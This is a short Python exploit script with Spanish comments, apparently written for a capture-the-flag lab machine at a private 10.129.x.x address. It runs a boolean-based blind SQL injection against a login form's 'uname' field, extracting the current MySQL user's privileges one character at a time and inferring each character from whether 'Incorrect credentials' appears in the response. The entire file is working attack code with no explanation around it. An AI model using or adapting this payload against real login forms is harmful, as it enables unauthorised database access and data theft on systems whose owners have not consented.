#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&*()-_=+[]{}|;:,.<>?/~`'\"\\"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    permisos = ""

    p2 = log.progress("Permisos")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select group_concat(privilege_type) from information_schema.user_privileges where grantee = concat(0x27, substring_index(current_user(), '@', 1), 0x27, '@', 0x27, substring_index(current_user(), '@', -1), 0x27)), %d, 1))='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                permisos += character
                p2.status(permisos)
                break

if __name__ == '__main__':

    makeRequest()

